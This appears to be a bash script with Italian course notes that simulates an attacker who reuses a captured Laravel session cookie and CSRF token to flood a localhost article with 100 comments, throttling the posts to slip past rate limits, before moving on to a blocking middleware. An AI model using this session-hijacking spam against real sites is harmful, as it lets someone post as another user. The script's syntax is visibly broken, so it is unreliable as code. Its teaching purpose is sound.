
#/////////////////////////// APPUNTI PUNTO 23 ////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////

URL="http://localhost:8000/articles/25/comments"

# Massimo richieste da inviare
NUM_REQUESTS=100

CSRF_TOKEN="fdsfsfdesdfrf65454rsefdgdfdfsdfdfdf" # Lo prendo da ispeziona elemento, dal form dentro value
#L'hacker sotto il profilo del utente con articolo 25 vuole postare al posto suo i commenti, per passare i controlli di sicurezza di Laravel su crfs abbiamo bisogno di prendere un token vero 


SESSION_COOKIE=""  #Sessione di Laravel
#Laravel session va preso dai cookie dal value


send_comment() {  #Facciamo una chiamata curl 
    local comment_number=$1
    curl -s -H "Cookie: $SESSION_COOKIE" -X POST -d "content=Commento di prova $1&_token=$CSRF_TOKEN" "$URL"
    }

    for {( i=1; i<= NUM_REQUESTS; i++ )} # Postiamo un commento da 1 a 100 ( il valore 100 lo abbiamo selezionato noi)

    do
      
      send_comment $i   #Qui lanciamo la funzione

      # APPUNTI PUNTO 27 /////////////////////////////////////////////////////////////////////////

      if ( $i -eq 5 ); then
      if [ ${(i % 5)} -eq 0 ]; then
      sleep 60

      fi 
      
      # FINE APPUNTI PUNTO 27 ////////////////////////////////////////////////////////////////////////7

      echo "Comment $i sent"

    done 

    #QUESTO SERVE A L' HACKER PER POTER CREARE UNO SCRIPT CHE GENERA N COMMENTI


    #/////////////////////////// FINE APPUNTI PUNTO 23 ////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////



    # APPUNTI PUNTO 24 CREIAMO UN MIDDLEWARE PER EVITARE LA RIPETIZIONE DA PARTE DELL'HACKER DEI COMMENTI
    # QUINDI SCRIVIAMO PHP ARTISAN MAKE:MIDDLEWARE BlockSuspiciousIPs   --> BlockSuspiciousIPs.php <----